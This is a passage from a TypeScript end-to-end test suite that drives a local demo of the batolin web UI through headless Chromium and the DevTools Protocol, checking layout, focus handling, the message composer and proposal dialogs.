      `hoverForCanvasTooltip timed out for ${selector}${label}: ${finalDiag}\npageErrors=${JSON.stringify(this.pageErrors)}\nconsoleErrors=${JSON.stringify(this.consoleErrors)}`,
    );
  }

  async screenshot(name: string): Promise<void> {
    const dir = process.env["E2E_SCREENSHOT_DIR"];
    if (!dir) return;
    mkdirSync(dir, { recursive: true });
    const res = await this.send("Page.captureScreenshot", { format: "png" });
    const data = String(res["data"] ?? "");
    if (data) writeFileSync(join(dir, `${name}.png`), Buffer.from(data, "base64"));
  }

  close(): void {
    try {
      this.ws.close();
    } catch {
      // ignore
    }
  }
}

/**
 * In a page's WebSocket as it asks for local.follow (`m`): kept in `window.__local`, `given` once
 * that is answered. The answer (`following`) has the whole local.status, the demo's own: what a
 * test puts in before it is gone again. Heard after the page, whose listener is there already.
 */
const LOCAL_FOLLOWED = `{
  const local = { ws: this, id: m.id, given: false };
  window.__local = local;
  this.addEventListener("message", (e) => {
    const got = JSON.parse(e.data);
    if (got.type === "following" && got.id === m.id) local.given = true;
  });
}`;

/**
 * In a page's WebSocket as it asks for board.follow (`m`): kept in `window.__board`, marking each
 * line in `syncedLines` once the demo's delayed initial `status` + `synced` burst has arrived so
 * synthetic `window.__push` status updates are never overwritten by it (#1182).
 */
const BOARD_FOLLOWED = `{
  const board = { ws: this, id: m.id, syncedLines: Object.create(null) };
  window.__board = board;
  this.addEventListener("message", (e) => {
    try {
      const got = JSON.parse(e.data);
      if (
        got.type === "event" &&
        got.id === board.id &&
        got.event?.type === "synced" &&
        typeof got.event?.line === "string"
      ) {
        board.syncedLines[got.event.line] = true;
      }
    } catch {}
  });
}`;

describe("batolin ui: opt-in headless Chromium E2E suite", {
  skip: CHROME_BIN === null && "NOT RUN: BATOLIN_E2E_CHROME names no Chrome",
}, () => {
  let demoPort = 0;
  let cdpPort = 0;
  let demoProc: ChildProcess | null = null;
  let chromeProc: ChildProcess | null = null;
  let userDataDir = "";

  async function openPage(url: string): Promise<{ cdp: CdpSession; targetId: string }> {
    const res = await fetch(`http://127.0.0.1:${cdpPort}/json/new?${encodeURIComponent(url)}`, {
      method: "PUT",
    });
    const tab = (await res.json()) as { id: string; webSocketDebuggerUrl: string };
    const cdp = await CdpSession.connect(tab.webSocketDebuggerUrl);
    return { cdp, targetId: tab.id };
  }

  async function closePage(cdp: CdpSession, targetId: string): Promise<void> {
    cdp.close();
    await fetch(`http://127.0.0.1:${cdpPort}/json/close/${targetId}`).catch(() => {});
  }

  before(async () => {
    demoPort = await freePort();
    cdpPort = await freePort();
    userDataDir = mkdtempSync(join(tmpdir(), "batolin-e2e-chrome-"));

    if (CHROME_BIN === null) throw new Error("BATOLIN_E2E_CHROME is not set");
    const demoScript = new URL("../demo/ui-demo.ts", import.meta.url).pathname;
    demoProc = spawn(process.execPath, [demoScript], {
      env: { ...process.env, PORT: String(demoPort), UI_DEMO_NO_AUTOPLAY: "1" },
      stdio: "ignore",
    });
    chromeProc = spawn(
      CHROME_BIN,
      [
        "--headless=new",
        `--remote-debugging-port=${cdpPort}`,
        `--user-data-dir=${userDataDir}`,
        "--no-sandbox",
        "--disable-dev-shm-usage",
        "--disable-extensions",
        // Nothing of the browser's own goes to the network.
        "--disable-background-networking",
        "--disable-component-update",
        "--disable-sync",
        "--no-first-run",
        "--no-default-browser-check",
        "--disable-gpu",
        "--window-size=1360,860",
        "about:blank",
      ],
      { stdio: "ignore" },
    );
    const startupTimeoutMs =
      Number(process.env["BATOLIN_E2E_STARTUP_TIMEOUT_MS"] ?? 30_000) || 30_000;
    await Promise.all([
      waitForHttp(`http://127.0.0.1:${demoPort}/signal-lab`, startupTimeoutMs),
      waitForHttp(`http://127.0.0.1:${cdpPort}/json/version`, startupTimeoutMs),
    ]);
  });

  after(async () => {
    const killAndWait = (proc: ChildProcess | null) =>
      new Promise<void>((resolve) => {
        if (!proc || proc.exitCode !== null) return resolve();
        proc.once("exit", () => resolve());
        proc.kill("SIGTERM");
        setTimeout(() => {
          if (proc.exitCode === null) proc.kill("SIGKILL");
          resolve();
        }, 1200);
      });
    await Promise.all([killAndWait(chromeProc), killAndWait(demoProc)]);
    if (userDataDir) {
      rmSync(userDataDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 120 });
    }
  });

  // Fails if choosing a thread in the timeline under the board stops the page from being drawn: the
  // board and the timeline then stay as they were, whatever happens on the line (#810).
  it("a thread chosen under the board: its seats stand out, until it is chosen again", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor('document.getElementById("line-select")?.options.length > 0');
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "my-fleet";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      const of = (sel: string) => `document.querySelectorAll('${sel}').length`;
      const [hi, dim] = ["is-hi", "is-dim"].map((c) => of(`#territory-graph [data-seat].${c}`));
      const chosen = of("#tl-body .tl-row.is-hi");
      // Timeline dock starts collapsed ("compact") by default; expand it before clicking a row.
      await cdp.waitFor(
        `${of("#territory-graph [data-seat]")} >= 5 && document.getElementById("timeline-dock")?.classList.contains("is-compact") === true && document.getElementById("tl-body")?.hidden === true`,
      );
      await cdp.click("#tl-toggle-size");
      await cdp.waitFor(
        `document.getElementById("tl-body")?.hidden === false && ${of("#tl-body .tl-row")} > 0`,
      );
      // The line's messages come in one after another, and its threads with them: until none has for
      // a while, the row that is pressed may move away.
      let rows = 0;
      for (let same = 0; same < 5; ) {
        const now = await cdp.eval<number>(of("#tl-body .tl-row"));
        same = now > 0 && now === rows ? same + 1 : 0;
        rows = now;
        await new Promise((r) => setTimeout(r, 200));
      }
      assert.deepEqual(await cdp.eval([hi, dim, chosen].join(" + ")), 0);
      await cdp.clickReal("#tl-body .tl-row");
      await cdp.waitFor(`${chosen} === 1 && ${hi} > 0 && ${dim} > 0`);
      const after = await cdp.eval<number>(of("#tl-body .tl-row"));
      assert.ok(after >= rows, `the timeline is there: ${after} of ${rows}`);
      await cdp.screenshot("02-thread-chosen");
      await cdp.clickReal("#tl-body .tl-row.is-hi");
      await cdp.waitFor(`${chosen} === 0 && ${hi} === 0 && ${dim} === 0`);
      assert.deepEqual([cdp.pageErrors, cdp.consoleErrors], [[], []]);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("Web App: 0034 decision inbox (proposal.show + join.claim), seat drawer, and operations view", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && document.getElementById("line-select")?.options.length > 0',
      );
      await cdp.waitFor('!document.getElementById("needs-pill")?.hidden');
      await cdp.screenshot("01-entry-desk");

      // Switch to my-fleet line
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "my-fleet";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor('!document.getElementById("territory-viewport").hidden');
      await cdp.waitFor('document.querySelectorAll("#territory-graph [data-seat]").length >= 5');
      await cdp.screenshot("02-spatial-canvas");

      // Under the chosen button of the tool group is its ground, though none has been pressed yet (#751).
      await cdp.waitFor(`["#tool-pan-btn"].every((sel) => {
        const button = document.querySelector(sel).getBoundingClientRect();
        const ground = document.querySelector(sel).parentElement.querySelector(".seg-slider").getBoundingClientRect();
        return button.width > 0 && Math.abs(ground.width - button.width) < 1 && Math.abs(ground.left - button.left) < 1;
      })`);

      // The lines between two that have not written to each other for ten minutes are gone, and stay
      // gone when the board is drawn anew: how far they have faded has to get past the page's CSP.
      // A line that just crossed QUIET_PAIR_MS fades linearly over 6s (`flow-fade`), so allow up to
      // 7.5s for any in-flight fade to reach 0 (#1286).
      const FLOWS = "#territory-graph .t-flow";
      await cdp.waitFor(
        `document.querySelector("${FLOWS}.is-quiet") !== null && document.querySelector("${FLOWS}:not(.is-quiet)") !== null`,
      );
      const quietDeadline = Date.now() + 7500;
      let opacities = { quiet: [] as number[], others: [] as number[] };
      while (true) {
        opacities = await cdp.eval<{ quiet: number[]; others: number[] }>(`(() => {
          const of = (sel) => [...document.querySelectorAll(sel)].map((e) => Number(getComputedStyle(e).opacity));
          return { quiet: of("${FLOWS}.is-quiet"), others: of("${FLOWS}:not(.is-quiet)") };
        })()`);
        if (
          opacities.quiet.length > 0 &&
          opacities.others.length > 0 &&
          opacities.quiet.every((o) => o === 0) &&
          opacities.others.every((o) => o > 0)
        ) {
          break;
        }
        if (Date.now() >= quietDeadline) break;
        await new Promise((r) => setTimeout(r, 120));
      }
      assert.ok(
        opacities.quiet.length > 0 &&
          opacities.others.length > 0 &&
          opacities.quiet.every((o) => o === 0) &&
          opacities.others.every((o) => o > 0),
        JSON.stringify(opacities),
      );

      // Helper: assert NO element carrying `hidden` is rendered with display !== "none".
      const assertNoVisibleHidden = async (stage: string) => {
        const leaks = await cdp.eval<string[]>(`(() => {
          const bad = [];
          for (const el of document.querySelectorAll("[hidden]")) {
            const disp = getComputedStyle(el).display;
            if (disp !== "none") {
              bad.push((el.id ? "#" + el.id : el.tagName.toLowerCase()) + " (display:" + disp + ")");
            }
          }
          return bad;
        })()`);
        assert.deepEqual(
          leaks,
          [],
          `[${stage}] elements with [hidden] must compute display:none, got: ${leaks.join(", ")}`,
        );
      };

      await assertNoVisibleHidden("board");

      // Open triage dock and inspect a line.rules proposal via proposal.show
      await cdp.click("#needs-pill");
      await cdp.waitFor('document.querySelector("#triage-dock [data-triage-proposal]") !== null');
      await cdp.click('#triage-dock [data-triage-proposal-kind="line.rules"]');
      await cdp.waitFor('!document.getElementById("proposal-sheet").hidden');
      await cdp.waitFor(
        '(document.getElementById("proposal-sheet")?.textContent ?? "").includes("放宽 open 规则")',
      );
      const passAttrs = await cdp.eval<{ type: string; autocomplete: string }>(`(() => {
        const inp = document.querySelector('#proposal-sheet input[type="password"]');
        return { type: inp?.getAttribute("type") ?? "", autocomplete: inp?.getAttribute("autocomplete") ?? "" };
      })()`);
      assert.equal(passAttrs.type, "password");
      assert.equal(passAttrs.autocomplete, "off");

      // Submit proposal.confirm with passphrase
      await cdp.eval(`(() => {
        const inp = document.querySelector('#proposal-sheet input[type="password"]');
        inp.value = "demo-passphrase";
        inp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click('#proposal-sheet [data-prop-confirm="1"]');
      await cdp.waitFor('document.getElementById("proposal-sheet").hidden');

      // Inspect hub.handover acceptance sheet -> confirm checkbox label wraps inside 500px sheet
      await cdp.waitFor(
        "document.querySelector('#triage-dock [data-triage-proposal-kind=\"hub.handover\"]') !== null",
      );
      await cdp.click('#triage-dock [data-triage-proposal-kind="hub.handover"]');
      await cdp.waitFor('!document.getElementById("proposal-sheet").hidden');
      await cdp.waitFor('document.getElementById("prop-same-user") !== null');
      const wrapCheck = await cdp.eval<{
        sheetScrollW: number;
        sheetClientW: number;
        labelW: number;
        sheetW: number;
        labelH: number;
      }>(`(() => {
        const sheet = document.getElementById("proposal-sheet");
        const lbl = document.getElementById("prop-same-user").closest("label");
        const sr = sheet.getBoundingClientRect();
        const lr = lbl.getBoundingClientRect();
        return {
          sheetScrollW: sheet.scrollWidth,
          sheetClientW: sheet.clientWidth,
          labelW: lr.width,
          sheetW: sr.width,
          labelH: lr.height,
        };
      })()`);
      assert.ok(
        wrapCheck.labelW <= wrapCheck.sheetW && wrapCheck.labelH > 24,
        `hub.handover checkbox label must wrap inside sheet: ${JSON.stringify(wrapCheck)}`,
      );
      assert.ok(
        wrapCheck.sheetScrollW <= wrapCheck.sheetClientW + 1,
        `proposal sheet must not overflow horizontally: ${JSON.stringify(wrapCheck)}`,
      );
      await cdp.click("#proposal-sheet .prop-head .ic-btn");
      await cdp.waitFor('document.getElementById("proposal-sheet").hidden');

      // Claim pending join -> calls join.claim then proposal.show and renders real verification code
      await cdp.waitFor('document.querySelector("#triage-dock [data-triage-join]") !== null');
      await cdp.click("#triage-dock [data-triage-join]");
      await cdp.waitFor('!document.getElementById("proposal-sheet").hidden');
      await cdp.click('#proposal-sheet [data-join-claim="1"]');
      await cdp.waitFor(
        '(document.getElementById("proposal-sheet")?.textContent ?? "").includes("A7F2-91C4")',
      );
      // A line that goes on in a second row goes on further in than any line begins (4 spaces at
      // most): a long name cannot look like a line of the page's own. Nor does it run out of the sheet.
      const rows = await cdp.eval<{ left: number[]; begins: number; over: number }>(`(() => {
        const sheet = document.getElementById("proposal-sheet");
        const ul = sheet.querySelector(".prop-lines ul");
        const li = (text) => { const e = document.createElement("li"); e.textContent = text; ul.append(e); return e; };
        /** The left edge of each row. */
        const lefts = (e) => {
          const r = document.createRange();
          r.selectNodeContents(e);
          const rows = new Map();
          for (const x of r.getClientRects()) {
            const top = Math.round(x.top);
            rows.set(top, Math.min(x.left, rows.get(top) ?? Infinity));
          }
          return [...rows.values()];
        };
        const long = li('  name: "' + "mac ".repeat(40) + "x".repeat(120) + '"');
        const deepest = li("    begins");
        const r = document.createRange(); r.setStart(deepest.firstChild, 4); r.setEnd(deepest.firstChild, 5);
        const out = { left: lefts(long), begins: r.getBoundingClientRect().left, over: sheet.scrollWidth - sheet.clientWidth };
        long.remove(); deepest.remove();
        return out;
      })()`);
      assert.ok(rows.left.length > 2, JSON.stringify(rows));
      assert.ok(
        rows.left.slice(1).every((x) => x > rows.begins + 1),
        JSON.stringify(rows),
      );
      assert.ok(rows.over <= 1, JSON.stringify(rows));
      await cdp.click("#proposal-sheet .prop-head .ic-btn");
      await cdp.waitFor('document.getElementById("proposal-sheet").hidden');

      // 0055 "For you" cross-line messages list (#715): top entry, first-in-panel when waiting,
      // disclaimer, folding, exact 0048 host chip, real ages, dismiss, inline reply_to, New message
      // empty default, and 420px narrow-window reachability.
      await cdp.waitFor(
        'document.getElementById("for-you-sec") !== null && !document.getElementById("for-you-sec").hidden && document.querySelectorAll("#for-you-sec .fy-card").length >= 3',
      );
      const fySnapshot = await cdp.eval<{
        topPillText: string;
        isFirstInStack: boolean;
        disclaimer: string;
        cardIds: string[];
        foldLabel: string;
        hasWindowCaveat: boolean;
        safeLinkText: string;
        agesHaveNaN: boolean;
      }>(`(() => {
        const sec = document.getElementById("for-you-sec");
        const stack = document.querySelector("#triage-dock .triage-stack");
        const ages = Array.from(sec.querySelectorAll(".tr-card-age")).map((a) => a.textContent ?? "");
        return {
          topPillText: (document.getElementById("for-you-pill")?.textContent ?? "").trim(),
          isFirstInStack: stack?.children[1]?.id === "for-you-sec",
          disclaimer: sec.querySelector(".fy-disclaimer")?.textContent ?? "",
          cardIds: Array.from(sec.querySelectorAll(".fy-card")).map((c) => c.getAttribute("data-for-you-id") ?? ""),
          foldLabel: sec.querySelector(".fy-fold-toggle")?.textContent ?? "",
          hasWindowCaveat: Boolean(sec.querySelector(".fy-window-caveat")?.textContent?.includes("session window")),
          safeLinkText: (sec.querySelector(".safe-link-btn")?.textContent ?? "").trim(),
          agesHaveNaN: ages.length === 0 || ages.some((t) => t.includes("NaN")),
        };
      })()`);
      assert.equal(fySnapshot.topPillText, "For you · 2");
      assert.equal(fySnapshot.isFirstInStack, true, "For you stands first when questions wait");
      assert.equal(fySnapshot.disclaimer, "Written by your sessions — not verified by batolin.");
      assert.deepEqual(
        fySnapshot.cardIds.slice(0, 3),
        ["01JF0000000000000000000001", "01JF0000000000000000000002", "01JF0000000000000000000004"],
        "waiting questions come first (oldest first), followed by newest done message with consecutive same-seat fold",
      );
      assert.ok(fySnapshot.foldLabel.includes("+1 more from @orch"));
      assert.equal(fySnapshot.hasWindowCaveat, true);
      assert.equal(fySnapshot.safeLinkText, "github.com");
      assert.equal(fySnapshot.agesHaveNaN, false);

      // "New message" starts on "Choose a seat" with Send disabled and active line's seats first
      await cdp.click("#fy-new-msg-btn");
      const newMsgInit = await cdp.eval<{
        val: string;
        firstOpt: string;
        secondOpt: string;
        sendDisabled: boolean;
      }>(`(() => {
        const sel = document.getElementById("fy-new-seat-select");
        const send = document.querySelector("#for-you-sec .fy-new-box button.fy-send-btn");
        return {
          val: sel?.value ?? "missing",
          firstOpt: sel?.options?.[0]?.textContent ?? "",
          secondOpt: sel?.options?.[1]?.textContent ?? "",
          sendDisabled: Boolean(send?.disabled),
        };
      })()`);
      assert.equal(newMsgInit.val, "");
      assert.equal(newMsgInit.firstOpt, "Choose a seat");
      assert.ok(newMsgInit.secondOpt.startsWith("my-fleet · @"));
      assert.equal(newMsgInit.sendDisabled, true);
      await cdp.click("#fy-new-msg-btn");

      // Dismiss cross-line waiting question on solo-desk:lead ("No answer needed")
      await cdp.click(
        '#for-you-sec .fy-card[data-for-you-id="01JF0000000000000000000002"] .fy-dismiss-btn',
      );
      await cdp.waitFor(
        '(document.querySelector(\'#for-you-sec .fy-card[data-for-you-id="01JF0000000000000000000002"]\')?.textContent ?? "").includes("No answer needed")',
      );

      // Reply inline to my-fleet:ios waiting question while keeping original message visible above,
      // and verify at 420px narrow window the panel stays inside with 12px margins and Send reachable
      await cdp.eval(`(() => {
        const card = document.querySelector('#for-you-sec .fy-card[data-for-you-id="01JF0000000000000000000001"]');
        const btn = Array.from(card.querySelectorAll("button")).find((b) => b.textContent?.includes("Reply"));
        btn.click();
      })()`);
      await cdp.waitFor(
        "document.querySelector('#for-you-sec .fy-card[data-for-you-id=\"01JF0000000000000000000001\"] textarea.fy-compose-input') !== null",
      );
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 420,
        height: 800,
        deviceScaleFactor: 1,
        mobile: false,
      });
      try {
        const narrowRects = await cdp.eval<{
          stackLeft: number;
          stackRight: number;
          sendLeft: number;
          sendRight: number;
          radioOverlap: boolean;
        }>(`(() => {
          const stack = document.querySelector("#triage-dock .triage-stack");
          const card = document.querySelector('#for-you-sec .fy-card[data-for-you-id="01JF0000000000000000000001"]');
          const send = card.querySelector("button.fy-send-btn");
          const delivery = card.querySelector(".drawer-compose-delivery");
          const actions = card.querySelector(".fy-compose-actions");
          const sr = stack.getBoundingClientRect();
          const br = send.getBoundingClientRect();
          const dr = delivery.getBoundingClientRect();
          const ar = actions.getBoundingClientRect();
          const horizOverlap = Math.min(dr.right, ar.right) - Math.max(dr.left, ar.left) > 1;
          const vertOverlap = Math.min(dr.bottom, ar.bottom) - Math.max(dr.top, ar.top) > 1;
          return {
            stackLeft: sr.left,
            stackRight: sr.right,
            sendLeft: br.left,
            sendRight: br.right,
            radioOverlap: horizOverlap && vertOverlap,
          };
        })()`);
        assert.ok(
          narrowRects.stackLeft >= 11 && narrowRects.stackRight <= 409,
          `420px panel must leave 12px free on each side: ${JSON.stringify(narrowRects)}`,
        );
        assert.ok(
          narrowRects.sendLeft >= 12 && narrowRects.sendRight <= 409,
          `420px Send button must stay inside window: ${JSON.stringify(narrowRects)}`,
        );
        assert.equal(
          narrowRects.radioOverlap,
          false,
          `420px delivery options must wrap without overlapping Enter session: ${JSON.stringify(narrowRects)}`,
        );
      } finally {
        await cdp.send("Emulation.clearDeviceMetricsOverride", {});
      }
      const inlineReplyCheck = await cdp.eval<{
        bodyVisible: boolean;
        warnVisible: boolean;
        windowCaveatCount: number;
      }>(`(() => {
        const card = document.querySelector('#for-you-sec .fy-card[data-for-you-id="01JF0000000000000000000001"]');
        return {
          bodyVisible: (card?.querySelector(".fy-body-text")?.textContent ?? "").includes("TestFlight"),
          warnVisible: (card?.querySelector(".drawer-compose-warn")?.textContent ?? "").includes("does not answer that prompt"),
          windowCaveatCount: card?.querySelectorAll(".fy-window-caveat").length ?? 0,
        };
      })()`);
      assert.equal(inlineReplyCheck.bodyVisible, true);
      assert.equal(inlineReplyCheck.warnVisible, true);
      assert.equal(inlineReplyCheck.windowCaveatCount, 0);

      // Focus retention across live dock signature changes: type half a sentence with real keystrokes,
      // let a `for_you` count update arrive (changing `#triage-dock[data-sig]`), then type words
      // starting with global shortcut keys (`t`, `h`, `v`) and verify focus never leaves the textarea!
      await cdp.eval(`(() => {
        const ta = document.querySelector('#for-you-sec .fy-card[data-for-you-id="01JF0000000000000000000001"] textarea.fy-compose-input');
        ta?.focus();
      })()`);
      await cdp.waitFor(
        "document.activeElement === document.querySelector('#for-you-sec .fy-card[data-for-you-id=\"01JF0000000000000000000001\"] textarea.fy-compose-input')",
      );
      const typeKeys = async (text: string) => {
        for (const ch of text) {
          await cdp.send("Input.dispatchKeyEvent", {
            type: "keyDown",
            key: ch,
            text: ch,
            unmodifiedText: ch,
          });
          await cdp.send("Input.dispatchKeyEvent", {
            type: "keyUp",
            key: ch,
          });
        }
      };
      await typeKeys("Use ");
      const sigBefore = await cdp.eval<string>(`(() => {
        const dock = document.getElementById("triage-dock");
        const sec = document.getElementById("for-you-sec");
        const ta = document.querySelector('#for-you-sec .fy-card[data-for-you-id="01JF0000000000000000000001"] textarea.fy-compose-input');
        window.__forYouDetached = false;
        window.__forYouInitialTa = ta;
        const obs = new MutationObserver((records) => {
          for (const rec of records) {
            for (const removed of rec.removedNodes) {
              if (
                removed === sec ||
                removed === ta ||
                (removed instanceof Element && (removed.contains(sec) || removed.contains(ta)))
              ) {
                window.__forYouDetached = true;
              }
            }
          }
        });
        obs.observe(dock, { childList: true, subtree: true });
        window.__forYouDetachObs = obs;
        return dock?.getAttribute("data-sig") ?? "";
      })()`);
      // Simulate another window marking an unread message read so `board.follow` pushes a new `for_you` count
      await cdp.eval(`(async () => {
        const cred = sessionStorage.getItem("batolin-ui-credential");
        await fetch("api", {
          method: "POST",
          headers: { "content-type": "application/json", authorization: "Bearer " + cred },
          body: JSON.stringify({ op: "person.mark", params: { message_ids: ["01JF0000000000000000000004"], as: "read" } }),
        });
      })()`);
      await cdp.waitFor(
        `(document.getElementById("triage-dock")?.getAttribute("data-sig") ?? "") !== ${JSON.stringify(sigBefore)}`,
      );
      // Continue typing starting with "the " ("t" is the panel collapse shortcut if focus dropped!)
      await typeKeys("the com.example.app.beta");
      const afterLiveType = await cdp.eval<{
        dockHidden: boolean;
        stillFocused: boolean;
        sameTextarea: boolean;
        everDetached: boolean;
        val: string;
      }>(`(() => {
        window.__forYouDetachObs?.disconnect();
        const dock = document.getElementById("triage-dock");
        const ta = document.querySelector('#for-you-sec .fy-card[data-for-you-id="01JF0000000000000000000001"] textarea.fy-compose-input');
        return {
          dockHidden: Boolean(dock?.hidden) || dock?.querySelector(".triage-stack") === null,
          stillFocused: document.activeElement === ta,
          sameTextarea: ta === window.__forYouInitialTa,
          everDetached: Boolean(window.__forYouDetached),
          val: ta?.value ?? "",
        };
      })()`);
      assert.equal(afterLiveType.dockHidden, false, "typing 't' must not collapse triage dock");
      assert.equal(
        afterLiveType.everDetached,
        false,
        "forYouElement and textarea must never be detached from the document (preserves IME composition)",
      );
      assert.equal(afterLiveType.sameTextarea, true);
      assert.equal(
        afterLiveType.stillFocused,
        true,
        "reply textarea must keep focus across dock update",
      );
      assert.equal(afterLiveType.val, "Use the com.example.app.beta");

      await cdp.click(
        '#for-you-sec .fy-card[data-for-you-id="01JF0000000000000000000001"] button.fy-send-btn',
      );
      await cdp.waitFor(
        '(document.querySelector(\'#for-you-sec .fy-card[data-for-you-id="01JF0000000000000000000001"]\')?.textContent ?? "").includes("Question · Answered")',
      );

      // Collapse triage dock, open @ui seat drawer directly from its in-place card on the board, verify enabled 0042 person-sender composer & read-only transcript
      await cdp.click("#needs-pill");
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');
      await cdp.clickReal('#territory-graph [data-seat="ui"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      const composerState = await cdp.eval<{
        inputDisabled: boolean;
        sendDisabled: boolean;
        turnChecked: boolean;
        nowChecked: boolean;
        nowNoteHidden: boolean;
      }>(`(() => ({
        inputDisabled: Boolean(document.getElementById("drawer-compose-input")?.disabled),
        sendDisabled: Boolean(document.getElementById("drawer-compose-send")?.disabled),
        turnChecked: Boolean(document.getElementById("drawer-compose-turn")?.checked),
        nowChecked: Boolean(document.getElementById("drawer-compose-now")?.checked),
        nowNoteHidden: Boolean(document.getElementById("drawer-compose-now-note")?.hidden),
      }))()`);
      assert.equal(
        composerState.inputDisabled,
        false,
        "composer input must be enabled for own seat",
      );
      assert.equal(
        composerState.sendDisabled,
        true,
        "send button stays disabled when draft is empty",
      );
      assert.equal(
        composerState.turnChecked,
        true,
        "default delivery must be 'when this turn ends'",
      );
      assert.equal(composerState.nowChecked, false, "'now' must never be pre-selected");
      assert.equal(
        composerState.nowNoteHidden,
        true,
        "'now' caveat stays hidden on default delivery",
      );

      await cdp.click("#drawer-compose-now");
      await cdp.waitFor('!document.getElementById("drawer-compose-now-note").hidden');
      const nowNoteText = await cdp.eval<string>(
        'document.getElementById("drawer-compose-now-note")?.textContent ?? ""',
      );
      assert.ok(
        nowNoteText.includes("only when the command it is running is done"),
        `unexpected 'now' caveat: ${nowNoteText}`,
      );
      await cdp.eval(`(() => {
        const inp = document.getElementById("drawer-compose-input");
        inp.value = "Ping from E2E";
        inp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click("#drawer-compose-send");
      await cdp.waitFor(
        'document.querySelectorAll("#drawer-sent-list .drawer-sent-row").length >= 1 && (document.getElementById("drawer-sent-list")?.textContent ?? "").includes("Delivered")',
      );
      await cdp.waitFor(
        '(document.getElementById("drawer-sent-list")?.textContent ?? "").includes("Received and looking at it now.")',
      );
      const afterSend = await cdp.eval<{ turnChecked: boolean; value: string }>(
        `({ turnChecked: Boolean(document.getElementById("drawer-compose-turn")?.checked), value: document.getElementById("drawer-compose-input")?.value ?? "" })`,
      );
      assert.equal(
        afterSend.turnChecked,
        true,
        "delivery resets to 'when this turn ends' after send",
      );
      assert.equal(afterSend.value, "", "draft clears after successful send");

      // Verify 0059 @ mention completion (adds zero recipients), "Also to…" own-seat picker (@copy disabled, names all recipients, disables Now), and structured file part attachment + retention notice
      const fanoutAndPasteCheck = await cdp.eval<{
        mentionPopOpen: boolean;
        mentionCompletedText: string;
        fanoutStillHiddenAfterMention: boolean;
        alsoPopOpen: boolean;
        hasCopyDisabled: boolean;
        hasForeignOrSource: boolean;
        fanoutChipSeat: string;
        nowDisabledWithSeveral: boolean;
        attachChipText: string;
        trayText: string;
        sendBtnText: string;
      }>(`(async () => {
        const inp = document.getElementById("drawer-compose-input");
        inp.value = "@";
        inp.selectionStart = 1;
        inp.selectionEnd = 1;
        inp.dispatchEvent(new Event("input", { bubbles: true }));
        const pop = document.getElementById("drawer-ref-popover");
        const mentionPopOpen = !pop.hidden;
        const mentionOpt = Array.from(pop.querySelectorAll('[role="option"]')).find(
          (b) => (b.getAttribute("data-ref-key") || "").startsWith("mention:") && !b.disabled,
        );
        if (mentionOpt) mentionOpt.click();
        const mentionCompletedText = inp.value;
        const fanoutStillHiddenAfterMention = Boolean(document.getElementById("drawer-fanout-bar")?.hidden);

        document.getElementById("drawer-compose-at").click();
        const alsoPopOpen = !pop.hidden;
        const opts = Array.from(pop.querySelectorAll('[role="option"]'));
        const hasCopyDisabled = opts.some(
          (b) => b.getAttribute("data-ref-key") === "fanout:copy" && b.disabled,
        );
        const hasForeignOrSource = opts.some((b) => {
          const k = b.getAttribute("data-ref-key") || "";
          return (
            k.includes("feishu") ||
            k.includes("cron") ||
            k.includes("github") ||
            k.includes("partner") ||
            k.includes("bob")
          );
        });
        const validFanout = opts.find(
          (b) => (b.getAttribute("data-ref-key") || "").startsWith("fanout:") && !b.disabled,
        );
        if (validFanout) validFanout.click();

        const fileInp = document.getElementById("drawer-compose-file");
        const dt = new DataTransfer();
        dt.items.add(new File(["check item 1\\ncheck item 2"], "checklist.md", { type: "text/markdown" }));
        fileInp.files = dt.files;
        fileInp.dispatchEvent(new Event("change", { bubbles: true }));
        // The page reads the file first, and then shows it: on a slow computer not at once.
        for (let i = 0; i < 100; i++) {
          if (document.querySelector("#drawer-attach-tray [data-attach-id]")) break;
          await new Promise((r) => setTimeout(r, 50));
        }

        const fanoutChip = document.querySelector("#drawer-fanout-bar [data-fanout-seat]");
        const attachChip = document.querySelector("#drawer-attach-tray [data-attach-id]");
        return {
          mentionPopOpen,
          mentionCompletedText,
          fanoutStillHiddenAfterMention,
          alsoPopOpen,
          hasCopyDisabled,
          hasForeignOrSource,
          fanoutChipSeat: fanoutChip?.getAttribute("data-fanout-seat") ?? "",
          nowDisabledWithSeveral: Boolean(document.getElementById("drawer-compose-now")?.disabled),
          attachChipText: attachChip?.textContent ?? "",
          trayText: document.getElementById("drawer-attach-tray")?.textContent ?? "",
          sendBtnText: document.getElementById("drawer-compose-send")?.textContent?.trim() ?? "",
        };
      })()`);
      assert.equal(
        fanoutAndPasteCheck.mentionPopOpen,
        true,
        "@ in composer must open mention completion",
      );
      assert.match(fanoutAndPasteCheck.mentionCompletedText, /^@[a-z0-9_-]+ $/);
      assert.equal(
        fanoutAndPasteCheck.fanoutStillHiddenAfterMention,
        true,
        "@name in prose must complete the name and add zero recipients (0059 §4)",
      );
      assert.equal(fanoutAndPasteCheck.alsoPopOpen, true, "Also to… must open own-seat picker");
      assert.equal(
        fanoutAndPasteCheck.hasCopyDisabled,
        true,
        "@copy (cannot_answer) must be disabled in Also to… options",
      );
      assert.equal(
        fanoutAndPasteCheck.hasForeignOrSource,
        false,
        "foreign seats and sources must not appear in Also to… popover",
      );
      assert.notEqual(fanoutAndPasteCheck.fanoutChipSeat, "", "must add selected own seat chip");
      assert.equal(
        fanoutAndPasteCheck.nowDisabledWithSeveral,
        true,
        "Now must be disabled when sending to several seats (0059 §4)",
      );
      assert.match(fanoutAndPasteCheck.attachChipText, /checklist\.md/);
      assert.match(
        fanoutAndPasteCheck.trayText,
        /Kept as long as the message, by default up to 14 days\./,
        "must show retention notice beside attached files (0059 §5, #888)",
      );
      assert.equal(
        fanoutAndPasteCheck.sendBtnText,
